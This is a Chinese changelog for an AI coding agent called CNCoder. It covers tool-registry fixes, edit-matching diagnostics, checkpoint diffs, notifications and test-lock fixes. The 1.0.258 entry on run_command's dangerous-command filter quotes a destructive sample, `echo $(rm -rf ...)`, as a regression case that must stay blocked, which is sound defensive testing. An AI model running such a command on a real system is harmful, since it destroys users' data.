- **mcp\_\_Tavily_Search\_\_tavily_search 幽灵工具（调用即"未注册"）**：该服务器未配置/未连接，但其 `mcp__` 工具名因磁盘缓存残留仍进入模型工具清单，模型看到就调用、调用必失败。**修复**：`refresh_mcp_tools` 末尾新增幽灵服务器检测（`detect_ghost_mcp_servers`），凡注册表中有 `mcp__{server}__{tool}` 但当前无任何客户端连接的服务器，一律从 registry 与工具清单清除（内置 `builtin_` 服务器始终放行）。新增单元测试 `test_detect_ghost_mcp_servers` 覆盖：幽灵服务器识别、多工具去重、内置/活跃服务器放行。[agent.rs](crates/cncoder-core/src/agent.rs)
- **mcp\_\_builtin_github\_\_list_repos 401 Requires authentication**：未配置 GitHub 令牌时请求 `/user/repos` 必然 401，此前只透传 GitHub 原文，模型无法判断根因。**修复**：① 无 token 且未指定 owner 时**提前拦截**，不发起注定失败的请求，直接给出可操作引导（配置 GITHUB_TOKEN/GH_TOKEN，或指定公开 owner 走公开端点）；② 401/403 统一转成带【原因与修复】的错误；③ `list_repos` 工具描述明确标注认证前提。新增测试 `test_github_list_repos_no_token_preemptive_guide` / `test_github_api_error_401_has_guidance`。[builtin\_mcp.rs](crates/cncoder-tools/src/builtin_mcp.rs)

### 改进：减少模型臆造工具名（create_file 等）

会话中模型臆造 `create_file`（真实名 `write_file`）、`begin_edit_transaction`（已移除）等不存在的工具名，报"工具不存在"后仍盲重试。三重修复从源头抑制：

1. **确定性别名映射**：`suggest_tool_names` 内置 create_file→write_file、create_folder→create_directory、modify_file→edit_file、list_files→list_directory 等高频臆造名映射，命中直接给出真实工具名（编辑距离匹配覆盖不了的场景）。[executor.rs](crates/cncoder-tools/src/executor.rs)
2. **未找到工具的错误信息升级**：由"工具不存在: xxx"升级为"工具不存在: xxx + 请只使用工具清单中提供的工具名，不要臆造或推测工具名"，切断"失败→误以为参数问题→重试同一臆造名"的循环。[executor.rs](crates/cncoder-tools/src/executor.rs)
3. **系统提示显式约束**：工具调用规范新增"只能用工具清单中的工具名，禁止臆造/拼写变体/想当然别名"，并列出常见误区对照表。[context.rs](crates/cncoder-core/src/context.rs)

新增集成测试 `test_unknown_tool_alias_suggests_real_tool` 覆盖 4 组臆造名→真实名建议。

### 改进：禁止重复全文读取（会话实测 10 次重读同一文件）

`session_20260912020802` 中 `ExamController.php` 被整文件读取 **10 次**（一次 multi_edit 失败引发连续 4 次整文件重读），composer.json/BaseModel.php 连续 3 次重复读。工具调用规范新增"禁止重复全文读取：已 read_file 过的文件不再重复全文读取，需要局部内容用 `read_file_lines` 按行范围增量读取"。[context.rs](crates/cncoder-core/src/context.rs)

### 修复：单元测试跨模块并行偶发失败（共享 CNCODER_HOME 竞态）

`cargo test -p cncoder-core` 全量并行时 `trajectory::test_append_db_reopen_preserves_seq` 与 `usage_accounting::test_append_multiple_dedup_projection` 必失败、隔离运行必通过。**根因**：三个模块（trajectory / usage_accounting / restart_snapshot）各自声明独立的 `static ENV_TEST_LOCK`，互不互斥，却都通过 `std::env::set_var("CNCODER_HOME", ...)` 修改进程级环境变量——并行时互相覆盖导致读错目录。**修复**：在 crate 根新增共享测试锁 `crate::test_env_lock()`，三个模块统一复用同一把锁。全量测试由"1957 通过 + 2 失败"恢复为 **1960 全部通过**。[lib.rs](crates/cncoder-core/src/lib.rs) / [trajectory.rs](crates/cncoder-core/src/trajectory.rs) / [usage\_accounting.rs](crates/cncoder-core/src/usage_accounting.rs) / [restart\_snapshot.rs](crates/cncoder-core/src/restart_snapshot.rs)

### 验证

- cncoder-tools：全量测试通过（含新增 3 个回归测试）。
- cncoder-core：1960 项单元测试全部通过（含新增幽灵检测测试）。
- 全工作区 `cargo check --workspace` 通过。

## [CLI/GUI 1.0.266] - 2026-09-12

### 修复：最新版实际会话暴露的三处工具失败

对最新版产生的近期会话（`session_20260912020802`，全面分析类任务）逐一核查工具调用失败，其中三处为**代码缺陷**，已修复：

- **web_fetch 抓取 GitHub 返回 403 Forbidden（×3 根因）**：GitHub 要求所有 REST/页面请求必须携带 `User-Agent` 头，否则按管理规则拒绝（"must have a User-Agent header"）。`get_web_fetch_client()`（web_fetch 共享 HTTP 客户端）此前未设置 UA，导致抓取 GitHub 仓库/搜索 API 常被拒，模型被迫改用 `http_request` 手动补 UA 兜底。**修复**：在 `execute_web_fetch` 的共享 `reqwest::Client` 注入默认 `User-Agent`（与 web_search 一致）。[executor.rs](crates/cncoder-tools/src/executor.rs)
- **check_code_health 空存根（调用即失败）**：该工具在 registry.rs 注册进模型工具清单，却无对应执行 handler，模型一调用即返回"尚未实现执行逻辑"，白消耗一次调用并误导。**修复**：移除该未实现 stub 的注册（全库无其它引用）；如需复杂代码健康统计，用 `grep_search`/`search_content` 组合或实现 handler 后再单独注册。避免发布"注册了却用不了"的空工具。[registry.rs](crates/cncoder-tools/src/registry.rs)
- **begin/commit/rollback/list_edit_transaction 四个编辑事务工具——注册即必败空存根**：四个 handler 全部依赖 `context.edit_transaction_callback`，而该回调在 CLI/GUI/server 所有入口统一为 `None`（从未接线），模型调用任何一个必然返回"编辑事务回调未配置"。与 check_code_health 同一类缺陷。**修复**：移除这四个工具的注册；多文件原子编辑由 `multi_edit` 承担，其内部已内置优雅降级（callback 为 None 时退化为非事务模式，仍保证原子性）。handler 与分发分支保留作为将来真正实现事务回调后的可恢复地基。[registry.rs](crates/cncoder-tools/src/registry.rs)

其余 4 次失败归因为环境/凭据，非代码缺陷（提示已足够明确，不重复诱导调用）：

- `mcp__Tavily_Search__tavily_search` 未注册：当前未连接该 MCP 服务器，属模型对可用工具集误判，工具已正确报"未注册"。
- `mcp__builtin_github__list_repos` 401 `Requires authentication`：GitHub 令牌未配置，缺凭据所致。
- `web_fetch` 之外的 `http_request` 抓 GitHub 仓库页：新版已携带 UA 后规避（见上）。

### 过程与 CodeGraph 观察

- 本次（最新版）`codegraph_report`/`codegraph_explore` 已可成功调用，印证 CodeGraph 索引自愈（WAL + 运行期重建）已让图谱在真实项目可用；随后模型仍较多用 `read_file` 整文件读"臃肿控制器"，符号级定位可进一步依赖 CodeGraph（配合 1.0.265 已强化的 `codegraph_search` 描述与系统引导）。

### 修复：编辑失败"反复出现"的深度根因（multi_edit / edit_file）

用户实测指出 `multi_edit` "old_text 未找到"不应反复出现。对会话 `session_20260912020802` 逐帧复盘发现：**一次 multi_edit 失败（#300）引发连续 4 次整文件 read_file + 3 次 edit_file 只为补缩进**。深入多角度、多边界排查后确认三类根因并修复（`executor.rs`）：

1. **未找到 old_text 时缺乏根因诊断**：multi_edit 仅报"未找到"，模型被迫盲读整文件再盲试。**修复**：对齐 edit_file，失败信息现在包含【根本原因】（基于过期内容/目标片段已被修改）、【解决方案】（read_file 取最新内容、用 codegraph_search 定位行号）、以及文件前 15 行真实内容，让模型一次性看清再编辑，切断"失败→重读→再盲试"循环。
2. **缩进无关匹配缺失**：edit_file 已有（`normalize_whitespace` + `map_fuzzy_pos_to_original`），multi_edit 没有。**修复**：multi_edit 在精确匹配失败时也尝试缩进/换行无关匹配，唯一命中自动修正整行并保留文件原有缩进（`new_text` 去前导空白），并给出 [模糊修正] 提示。
3. **部分缩进子串命中破坏行缩进**（历史会话反复修缩进的根因）：当 old_text 以空白开头且命中位置落在行缩进中间（如 2 空格命中 4 空格行）时，直接精确替换会把缩进砍半，导致模型编辑后又得多次 edit_file 补缩进。**修复**：multi_edit 与 edit_file 均检测该边界（`hit_offset < line_indent`），回退到缩进无关整行修正，无法可靠修正时明确报错并给出该行真实内容。

新增 4 个边界回归测试（`test_multi_edit_not_found_enhanced_diagnosis` / `test_multi_edit_indent_insensitive_auto_fix` / `test_multi_edit_partial_indent_substring_preserved` / `test_edit_file_partial_indent_substring_preserved`）。cncoder-tools 全量 808 测试通过。

## [CLI/GUI 1.0.265] - 2026-09-12

### 修复：重开 APP 后聊天记录时间变成"打开时刻"（根治）

此前关闭再打开 APP，各条聊天记录显示时间会变成重开那一刻，且每次重开都不一致。经查根因（非猜测，用真实会话数据复现并实测验证）：

- **测量证据**：对真实会话文件复刻后端 `get_session`，事件重建出 **293 条 assistant / 10 条 user** 展示项，而持久化消息仅 **48 条 assistant / 5 条 user**（压缩把多轮内容折叠成 summary，消息被移出但事件未折叠）。两者严重不对应。
- **根因**：`AgentStreamEvent::InferenceComplete` 持久化时虽已携带真实 `created_at`，但后端 `get_session`/`resume_session` 序列化事件时用 `..` 把该字段**丢弃了**；`AgentStreamEvent::User` 甚至没有 `created_at` 字段。前端 `rebuildDisplayItemsFromEvents` 因事件无时间，对每条 user/assistant 用 `new Date()` 兜底成"打开时刻"。旁路的 `backfillOriginalTimestamps` 靠内容匹配最多回填 48 条，其余约 245 条落回重开时刻 → 重开即变时间。

**修复（让时间源头自带时间，而非事后旁路凑）**：

- `crates/cncoder-core/src/agent.rs`：`AgentStreamEvent::User` 新增 `created_at` 字段（`serde(default, skip_serializing_if=Option::is_none)`，旧会话兼容）。
- `gui/src-tauri/src/lib.rs`：发送用户消息时给 `User` 事件写入 `Some(Utc::now())`；`get_session` 与 `resume_session` 将 `user` / `inference_complete` 事件的 `created_at` 透传给前端。
- `gui/src/utils/chatTransformers.ts`：`rebuildDisplayItemsFromEvents` 生成 user 项直接读 `event.created_at`；assistant 项新增 `pendingAssistantTs`，由 `inference_complete` 事件透传的真实时间驱动，无该字段才回退 `new Date()`。
- `gui/src/types/index.ts`：事件类型新增 `created_at?`。
- `gui/src/components/ChatPanel.tsx`：`backfillOriginalTimestamps` 传入 `session.createdAt` 作为最终兜底，确保旧会话（事件无 created_at）匹配不到时也落到固定创建时间而非重开时刻。

**验证**：对真实会话数据的决定性复现测试，重开候选条目由修复前 4 条降至 **0**；chatTransformers 全部 84 项原有测试通过，`cncoder-core` 与 GUI 后端 `cargo check` 通过，前端 `vue-tsc` 无新增类型错误。

### 改进：CodeGraph 高频使用，减少无效读取与 Token

对真实会话文件（`session_20260910191814` 等）实证统计工具调用：

- **测量证据**：`codegraph_search` 仅调用 **2 次且全失败**（`database disk image is malformed`），而 `read_file`(80)/`read_file_lines`(64)/`grep_search`(62) 成为暴力读文件主力——每轮大量读取无关内容、浪费 Token。
- **根因**：会话运行期为旧版本，`codegraph_search` 一旦失败，模型即放弃 CodeGraph 转而 grep/read。失败两大来源：① CodeGraph SQLite 索引损坏（运行期后台索引并发写导致 FTS 页损坏，**已在此前版本用 `open_self_healing` + 查询命中时重建重试修复**）；② 模型参数生成缺字段（edit_file 缺 `path`/`old_str`、apply_patch 缺 `type`）——属可恢复错误，系统已按中性样式提示模型自我纠正。
- **本版增强**：`crates/cncoder-tools/src/codegraph_tools.rs` 强化 `codegraph_search` 工具描述，明确【优先使用】语义——定位符号/定义/引用时一律先用它拿到精确文件+行号再精确 `read_file`，禁止 `read_file` 全文扫描或 `grep_search` 反复搜同一符号，`grep_search` 仅用于字符串常量/注释/配置值。配合既有"CodeGraph 使用指南（含强制流程）"系统提示与自动索引，从工具选择层驱动模型优先 CodeGraph，减少对项目文件的无效读取、降低 Token 消耗、提升效率。

## [CLI/GUI 1.0.264] - 2026-09-11

### 修复：系统通知真正弹出右下角气泡 + 声音

此前"任务完成"提示只降级显示在应用内 Toasts，系统通知从未真正弹出。根因有二，均已修复：

- `gui/src/services/notification.ts`：Tauri v2 插件命令命名空间错配。前端用 `invoke("notification:notify")` 调用，而插件的真实命令是 `plugin:notification|notify`（`is_permission_granted` / `request_permission` 同理）。命令名不匹配导致 `invoke` 抛错，`sendNotification` 总是落入 catch 降级为应用内弹窗。改为正确的 `plugin:notification|*` 前缀后，系统气泡与声音可正常弹出。
- `gui/src-tauri/src/lib.rs`：在 setup 钩子中对 Windows 进程调用 `SetCurrentProcessExplicitAppUserModelID("com.cncoder.app")`（与 tauri.conf.json 的 `identifier` 一致）。此前缺失 AUMID，WinRT ToastNotificationManager 在 Windows 上静默失败。
- 启动时权限申请：`App.tsx` 已调用 `ensureNotificationPermission()`（首次请求系统权限，已授权则直接放行），结合上述修复，任务完成时在操作系统右下角弹出通知并播放声音。

### 修复：codegraph_search 工具反复失败（23:37 后多次工具调用失败）

排查会话日志：失败工具为 `codegraph_search`，报错 `SQLite 错误: database disk image is malfunction`（索引损坏）。根因：

- `open_self_healing` 仅在**打开时**探测 FTS 健康度；后台索引器并发写入中断导致 FTS 索引在**运行期**中途损坏时，打开的连接后续 `search()` 命中损坏页即失败，而此前的失败只会返回给模型，不会自愈，表现为多次工具调用连续失败。

针对性修复（`crates/cncoder-tools/src/codegraph_tools.rs`）：

- 新增 `is_sqlite_corrupt_err`：识别 `malformed` / `malfunction` / `corrupt` 型 SQLite 损坏错误。
- `execute_codegraph_search`：查询命中损坏型错误时丢弃当前句柄并重开（`open_self_healing` 此时可探测到损坏 → 自动删除重建全量索引），重试一次。把"不可恢复的连续失败"转变为"自愈后的单次重试"。
- 回归测试 `test_is_sqlite_corrupt_err`（4 例命中 + 2 例非损坏不误判）。

### 修复：扩展工具注册在异步运行时内 blocking_read() 触发 panic

`cncoder-cli/src/main.rs`、`provider_factory.rs` 的 `create_executor` 原先在 async 上下文中对 `Arc<RwLock<PluginRuntime>>`（tokio RwLock）调用 `blocking_read()`，在 tokio 运行时内可能 panic（`there is no reactor running`）。改为由调用方在 async 上下文中经 `read().await` 先取出 `extension_tools` 再传入 `create_executor`，彻底规避。

## [CLI/GUI 1.0.263] - 2026-09-11

### 新增：运行时宿主扩展（差距 F）—— registerTool + 动态上下文资源

对标 Pi 的"活体宿主 API"，让扩展能运行期程序化注册新工具并注入动态上下文，无需改 Rust 源码即可热插拔新能力。

`crates/cncoder-plugins`：

- **新增 `extensions.rs`**：`HostExtension`（一次扩展 = 自定义工具 + 动态上下文资源）、`DynamicResource`（Text / File / Glob 三类来源）、`ExtensionManifest`（`extension.json` 容器）；`load_extensions_from_dir` 扫描 `<root>/.cncoder/extensions/*/extension.json`（含 `.claude` 兼容目录），并把 File/Glob 相对路径绝对化到扩展目录。
- **轻量 glob 展开 `expand_glob`**：纯 std 实现，支持 `**`（递归）、`*`（通配）、`?`（单字符），覆盖 `**/*.ext` / `dir/*.md` 常见场景，不引第三方 crate。
- **渲染 `render_dynamic_resources`**：把资源的流 / 文件 / glob 内容渲染为 `[扩展动态资源] <resource id=...> ... [/扩展动态资源]` 可注入系统提示的文本块。
- **PluginRuntime 宿主 API**：新增 `register_extension` / `extensions` / `extension_tools` / `dynamic_resources` / `render_dynamic_resources`，`new` 与 `reload` 均扫描扩展目录，实现扩展增删随热重载生效。

执行器接入（扩展声明的工具经既有 `register_custom_tools` 流入模型可用工具列表）：

- `cncoder-cli/src/main.rs`、`provider_factory.rs`：`create_executor` 把 `extension_tools()` 并入自定义工具注册。
- `cncoder-server/src/main.rs`：服务端执行器启动时注册宿主扩展工具。
- `gui/src-tauri/src/lib.rs`：GUI 执行器构建时注册宿主扩展工具。

动态上下文注入（单处薄接入）：

- `cncoder-core/src/agent.rs`：会话初始化注入项目指令处，同步渲染宿主扩展动态资源并经 `add_system_prompt` 注入系统提示，实现"加一个 `extension.json` 即注入新上下文 + 提供新工具"。

回归测试：`extensions.rs` 6 项（渲染/文件/glob/清单往返/目录发现）+ `agent.rs` 1 项（扩展动态资源渲染与注入）。

## [CLI/GUI 1.0.262] - 2026-09-11

### 新增：模型接入认证层（差距 E · 阶段1）——通用 OAuth token 模型 + 跨进程持久化

`crates/cncoder-models`：

- **新增 `auth.rs`**：`OAuthToken`（access_token / refresh_token / issued_at / expires_in，含 `is_valid` 提前续期窗口判定与 `expires_at`）与 `AuthTokenStore`（令牌按 provider 落盘到 `~/.cncoder/auth/<provider>.json`，负载 `load/save/remove`；写入采用"临时文件+改名"避免半截 JSON）。为后续 device-code 登录流与多账号铺路。特殊签名类认证（Bedrock SigV4、Gemini `?key=`）不属于"可经 OAuth 取得的 Bearer token"，不并入本抽象。
- **文心一言改造**：`WenxinProvider` 复用 `OAuthToken` + `AuthTokenStore`，`get_access_token` 改为三档兜底——内存缓存 → 本地持久化令牌（跨进程冷启动免换取）→ `client_credentials` 申请新令牌并缓存落盘；token 过期判定由固定"29 天"改为以服务端 `expires_in` 为准（缺省 30 天、留 1 天续期窗口）。
- 持久化保存失败仅记 warn 不影响本次使用；token 落盘路径由既有 `harden_permissions` 体系统一收紧权限。

> 阶段2（device-code 交互流 + GUI 登录/多账号）另行排期。

## [CLI/GUI 1.0.261] - 2026-09-11

### 新增：借鉴 Pi 的延续项落地（工具意图日志消费方 / 分支摘要 / 故障切换可见）

接续 1.0.260 已落地的差距 A/B/C/D，本轮补齐继续项清单（`crates/cncoder-core`）：

- **差距一（工具意图日志的崩溃恢复消费方 · `agent.rs` + `tool_intent_log.rs`）**：新增 `close_pending_writes()`——崩溃时把 `replay=Never` 的写类未完成意图标记为 interrupted 并返回其 id；`AgentLoop` 新增 `set_tool_intent_log_dir` / `recover_interrupted_tool_calls()`，在 GUI 会话初始化时对崩溃恢复的写意图注入"工具执行被中断，结果未知，请重新评估后继续"的中断标记消息，避免 Agent 在结果未知的情况下假定写入成功或失败。
- **差距二（切分支生成父分支摘要 · `context.rs` + `session.rs`）**：`ContextManager.generate_branch_summary()` 基于既有结构化摘要规则（actions/decisions/files/tools/progress）生成 `<branch__summary>` XML 摘要；分支会话创建时将其作为 system 消息注入新分支最前，之前工作的高层语义得以保留，避免新分支丢失上下文。
- **差距三b（故障切换可见 · `agent.rs`）**：路由发生模型回退时不再只发一句"模型已自动切换"，改用 `ProviderFailoverPrompt` 生成包含源/目标 provider、失败原因与**预估重发 input tokens** 的中文提示（依托 `estimate_tokens_from_chars` 按用户输入字符数估算），通过 `AgentStreamEvent::Warning` 以中性样式告知用户，避免静默切换造成的 token 消耗无感知。

## [CLI/GUI 1.0.260] - 2026-09-11

### 新增：借鉴 Pi 的差距补齐（工具并行执行 / per-file 队列 / 提示词模板 / 工具意图日志 + 工具记忆）

深入通读 Pi（Anthropic 开源编码智能体）`agent/src/harness` 源码后落地 4 项已验证差距，见 `.trae/documents/pi-gap-improve.md`（第三版）：

- **差距 A（工具级并行执行 · 安全子集，`crates/cncoder-core/src/agent.rs`）**：把工具执行主循环重构为三阶段 `process_tool_calls`——Phase 1 逐项守卫检查（空工具名/JSON 解析/PreToolUse Hook/配置保护/沙箱/AgentMode/冷却/重复熔断/只读去重），Phase 2 全只读批用 `FuturesUnordered` 并发执行（结果按序号归位），写类或单调用仍串行，Phase 3 按原始索引顺序输出，`tool_result` 序列与 `tool_calls` 完全一致；只读工具无副作用故并发安全。
- **差距 B（per-file 变更串行队列 · 新增 `crates/cncoder-core/src/file_mutation_queue.rs`）**：按规范化路径为每个文件维护异步互斥锁，`with_file_lock(path, fut)` 提供作用域锁，同一文件读写严格互斥、不同文件可并发——未来并行写文件的安全前提。
- **差距 D（提示词模板 · 新增 `crates/cncoder-core/src/prompt_templates.rs`）**：扫描 `.cncoder/prompts/*.md` 的 YAML frontmatter（name/description/arguments）+ 正文参数替换（`$1/$@/$ARGUMENTS/${@:N}/${name}`），供模型/用户按名调用拼装上下文。
- **差距 C（工具意图日志 + 操作级工具记忆 · 新增 `crates/cncoder-core/src/tool_intent_log.rs`）**：以 `tool_call_id` 为键、JSONL 落盘的工具意图日志，记录 `{tool_name, args_hash, replay, status}`；执行前写 `Pending`、完成后写 `Done`；`replay=Safe`（只读）与 `never`（写类）用于崩溃恢复分类；提供 `set_memo`/`load_memo` 支持工具跨崩溃保留自身进度（差距 C），为"工具意图日志 + 中断标记 + 安全重放"（差距一）提供数据基础。

本版仅落地基础模块与只读并行安全子集；差距 C 的崩溃自动重放/中断注入消费方（差距一）、分支摘要（差距二）、故障切换可见（差距三b）留待后续。

## [CLI/GUI 1.0.259] - 2026-09-11

### 修复：工具调用失败提示重复工具名、且有时只显示无意义噪音行

- **根因**：失败提示文案把工具名重复了（原始 `error_message` 带"工具 x 执行失败"前缀，又在工具卡片旁重复显示）；且清洗逻辑把"Error: <详情>"这类携带真实排错信息的行也一并过滤掉了（如 Playwright 浏览器导航失败的 `net::ERR_ABORTED`），导致只显示无意义的"Call log:"噪音行。
- **修复（`gui/src/utils/chatTransformers.ts`）**：新增 `cleanToolErrorReason` / `fallbackToolErrorText`，彻底去掉"工具 x 执行失败"前缀以去重工具名；剥离 ANSI 控制码；只丢弃纯表头噪音（`### Error` 等），保留 `Error: <详情>` 并去掉其前缀，只暴露具体原因；无法给出原因时前端改用不带工具名的中性兜底文案（读文件类为"读{路径}未成功"，其余为"执行未成功"）。
- **排障**：排查了 15:48 后两次 `mcp__Playwright__browser_navigate` 失败——①首次调用 30s 超时，根因是 Playwright 浏览器冷启动慢于 MCP 响应超时（瞬时、可重试，模型已自动重试）；②重试导航报 `net::ERR_ABORTED`，是上文超时后标签页残留导航状态导致的瞬时浏览器导航失败，非代码缺陷。此类失败为瞬时性，模型依赖 `should_retry` + 自动重试即可恢复。

## [CLI/GUI 1.0.258] - 2026-09-11

### 修复：插话后模型可能忘记继续原任务，提前结束本轮

- **根因**：任务执行中用户"插话"（软中断）注入的补充信息被视为独立指令，部分模型可能据此提前结束本轮，忘记继续插话前尚未完成的任务。
- **修复（`crates/cncoder-core/src/soft_interrupt.rs`）**：注入的用户补充信息末尾追加兜底指令"请在处理以上补充信息后，继续完成你尚未结束的原有任务，不要提前结束本轮任务。"

### 修复：`run_command` 误将良性 PowerShell 只读命令判为"危险命令"

- **根因**：POSIX 命令替换启发式（`$(` / 反引号）对 PowerShell 也会生效，但 `looks_like_powershell` 识别面过窄（仅 $_ / $env: / ForEach-Object 等），无法识别 `$p = '...'` 变量赋值、`.NET 静态调用（`[System.IO.File]::ReadAllBytes`）以及 `Write-Host`/`Get-Content\` 等常见 cmdlet，导致内联 PowerShell（如本次真实故障中的 BOM 检查命令）被误拦。
- **修复（`crates/cncoder-tools/src/executor.rs`）**：强化 `looks_like_powershell`，新增识别 .NET 静态调用 `]::`、常见 PowerShell cmdlet、以及 `$ident = ...` 变量赋值（新增 `regex_var_assign` 手写扫描，仅认含赋值符 `=` 的形态，保住 POSIX 命令替换拦截）。补充今天真实命令回归断言，`echo $(rm -rf ...)`/反引号命令替换仍被拦截。

### 修复：`read_file_lines` 因参数名混淆（offset/limit）被参数校验拦截

- **根因**：`read_file_lines` 的 schema 硬性 `required:["start_line","end_line"]` 且不含别名；模型把 `read_file` 风格 `offset`/`limit` 误用到 `read_file_lines` 时，JSON Schema 校验（先于执行函数）直接拒绝，报"start_line is a required property"。
- **修复（`crates/cncoder-tools/src/registry.rs` + `executor.rs`）**：schema 新增 `start`/`end`/`offset`/`limit` 别名属性并移除硬性 required；执行函数按能力降序解析，`offset`(0-based)+`limit` 正确换算为 `start_line`/`end_line`，仅给 `start_line` 时默认读该行。

## [CLI/GUI 1.0.257] - 2026-09-11

### 增强：文件变动列表过滤掉为完成任务临时生成的脚本文件

- **问题**：AI 完成任务时常会写入 `temp/verify_*`、`tmp/probe`、`scratch/helper` 等一次性临时脚本，它们出现在"文件变动"列表（含任务总结的内联列表与全量模态框）中，干扰对真实改动的查看。
- **修复（`gui/src-tauri/src/lib.rs`）**：新增 `is_temp_script_file` 判定，在 `get_session_changes` 汇总时跳过此类文件（同时不影响 modified/added/deleted 计数）。规则为通用启发式：路径含临时目录段（`temp`/`tmp`/`scratch`），或文件名带 `temp_`/`tmp_`/`verify_`/`tst_` 前缀、`_temp`/`_tmp` 后缀、`.tmp` 扩展名。任务总结的文件变动（同样来自 `get_session_changes`）一并生效。
- **验证**：新增 `is_temp_script_file_tests` 回归测试 3 项全通过；`cargo check` 通过。

## [CLI/GUI 1.0.256] - 2026-09-11

### 修复：项目仪表盘"今日 Token 使用仍为 0"，并实现今日/本周/本月卡片点击联动

- **根因**：`get_dashboard_stats` 的"今日/本周/本月"Token 统计此前依赖**会话事件流**（`InferenceComplete` 的 token 明细）。会话事件在持久化/重启后不一定完整保留每条推理的 token 与时间戳，导致今日用量长期为 0，多次小修未能根治。
- **修复（`gui/src-tauri/src/lib.rs`）**：改为以**权威用量账本** `usage_accounting`（每日 JSONL + SQLite 投影，`agent.rs` 每次推理均写入）为数据源，统一按"推理实际发生日"聚合今日/本周/本月的 输入/输出/缓存命中/成本/按模型分布；会话事件值先复位再覆盖，避免双重计数；仅当账本为空时才回退到会话事件结果。
- **交互（`gui/src/components/Dashboard.tsx` + `gui/src/types/index.ts`）**：新增 `period`（今日/本周/本月）状态，三个卡片改为可点击；下方"输入/输出分配 / 输入命中 / 按模型分类"随所选区间联动更新对应数据。
- **验证**：`cargo check`（gui）通过；前端 `Dashboard.test.tsx` 10 项 vitest 全通过（含区间联动用例）。

## [CLI/GUI 1.0.255] - 2026-09-11

### 修复：更新下载完成后切换页面再返回，状态丢失导致需重新下载

- **根因**：前端 `UpdateSettings` 的 `checkResult` 存于组件本地 state，页面切换（组件卸载）即丢失，切回时结果区不渲染；且 `checkUpdate` 无条件把 phase 重置为 `idle`，用户再点"检查更新"后又回到"下载"按钮，观感上像重新下载（后端 `download_to_file` 实际有断点续传，并不会真的重新下载）。
- **修复（`gui/src/services/update.ts`）**：新增 localStorage 持久化 `cncoder.update.readyDownload` 存储"已下载就绪"信息（版本/exePath/exeSize）；`downloadUpdate` 成功后写入；`checkUpdate` 若该版本已本地就绪则保持 `ready` 而不重置 `idle`；`installUpdate` 发起时清除。
- **修复（`gui/src/components/UpdateSettings.tsx`）**：组件初始化时若存在持久化的就绪信息且全局状态为 ready，则恢复 `checkResult` 并展示"安装包已就绪 + 立即安装并重启"，页面切换后不再需要重新下载。
- **验证**：前端 249 项 vitest 全部通过；`tsc --noEmit` 通过。

### 修复：任务总结"文件变动"列表仅个别文件显示增删行数（全面梳理基线解析）

- **根因**：`get_session_changes` 为"修改"文件统计行数依赖 `diff_checkpoint_file_with_current`，而基线内容来源单一且脆弱，任一环节失败该文件行数即变 0，多点叠加导致展开列表里大部分文件缺行数：
  1. **基线检查点缺失**：写操作前自动检查点会"超限清理"（`create_checkpoint_background` 末尾 `cleanup()`），历史基线被 GC 后 `load_checkpoint` 报错 → 该文件直接命中 Err 分支 0 行数（如 `src/Views/admin/monitor/select.php`）。
  2. **快照内容为空**：`snapshot_file` 在文件暂缺/读取失败时 `content=None`，当作"新增"或恢复失败；历史版本 git 快照成功时还跳过 per-file 快照。
  3. **后台快照竞态**：自动检查点用 `tokio::spawn` 后台抓取文件内容，可能比写工具更晚执行 → 快照 = **写后**内容 → `old==new` 判定"未变化"，行数统计为 0。
- **修复（checkpoint.rs）**：新增统一基线解析 `resolve_baseline_content`，按可靠性降序多来源兜底：检查点 per-file 快照内容 → 检查点记录的 git 树哈希 → **git HEAD 基线**（即使基线检查点已被清理也能恢复）；并增加竞态判定——检查点候选与当前相同但 HEAD 与当前不同时，判定快照为"写后捕获"，改用 HEAD 回填写前基线。`diff_checkpoint_file_with_current` 改用它（不再因检查点缺失直接报错），`diff_session_file` 同步受益。
- **增强（非 git 工作区支持）**：上述 git 兜底仅用于 git 仓库。为让**未使用 git 版本管理**的工作区也能稳定显示行数，新增"会话写前基线"：`record_session_change`（在写工具真正执行前）由主线程**同步**读取文件"写前内容"存入 `SessionBaseline`，不依赖后台快照竞态、不依赖 git。`get_session_changes`/`diff_session_file` 优先用该基线对当前磁盘做精确 diff；基线缺失时回退检查点/git 逻辑。
- **修复（gui lib.rs）**：删除 `was_new` 分支中引用了不存在函数 `read_git_tree_file_for` 的无效降级（新增文件在基线时刻尚不存在，git 树/HEAD 均不含它，本就无法恢复其"删除前行数"），消除编译失败隐患，简化逻辑。
- **验证**：新增回归测试 `test_diff_race_snapshot_falls_back_to_git_head`（模拟快照竞态捕获写后内容，HEAD 兜底算出正确增删行数）、`test_session_baseline_counts_lines_without_git`（非 git 目录下写前基线正确算行数）；checkpoint 41 项测试通过；`cargo build -p cncoder-gui` 通过。

## [CLI/GUI 1.0.254] - 2026-09-11

### 修复：任务总结"文件变动"的增删行数不显示

- **根因**：Agent 写操作前自动检查点走 `create_checkpoint_background`（`cncoder-core/src/checkpoint.rs`），其中**仅当 git 快照失败/非 git 仓库（`git_tree_hash.is_none()`）才保存 per-file 内容快照**。项目是 git 仓库时基线检查点 `file_snapshots` 恒为空 → `diff_checkpoint_file_with_current` 找不到快照直接报错 → `get_session_changes` 中该文件行数按 0 处理 → 前端 LineCountBadge（+绿/-红）因均为 0 不渲染。同步版 `create_checkpoint` 无此问题（注释明确"无论是否 git 仓库都保存内容快照"）。
- **修复（checkpoint.rs）**：`create_checkpoint_background` 与同步版一致，**无论 git 快照是否成功都保存 file_snapshots**；git 快照仍仅用于整树快速回滚。新增回归测试 `test_background_checkpoint_saves_snapshots_in_git_repo`（git 仓库中后台检查点快照非空且内容完整）。
- **增强（gui lib.rs `get_session_changes`）**：`was_new` 新增文件若已被删除（如验证后清理的临时文件），磁盘读不到行数时回退到基线检查点快照统计"删除前创建的行数"，避免新增文件行数显示 0。
- **验证**：cncoder-core 1933 项测试通过（含新回归测试；2 项既有 flaky 串行通过，与本次无关）；GUI cargo check 通过。

## [CLI/GUI 1.0.253] - 2026-09-11

### 修复：Agent 运行中发送的补充消息"排队了但没真正发给 LLM"

- **根因**：Agent 运行期间用户发送的消息经 `queue_user_steer` 入队 soft_interrupt 队列，Agent 只在**下一次迭代边界**（`drain_steering_queue`）或**工具执行后**（G14）消费。若消息在最后一次迭代推理期间到达，Agent 已不会再进入新迭代 → 消息残留队列、Agent 结束后无人消费，前端又无条件清空"排队中"提示 → 用户看到消息排队却从未被 LLM 处理。
- **后端（`gui/src-tauri/src/lib.rs`）**：Agent 完成（Ok 分支）时，将残留的 `UserMessage` 软中断转交 E4 `pending_messages` 队列，由 E4 逻辑 emit `process-queued-message` 让前端重发，形成闭环；Agent 运行中的常规消息仍走迭代边界注入，不受影响。
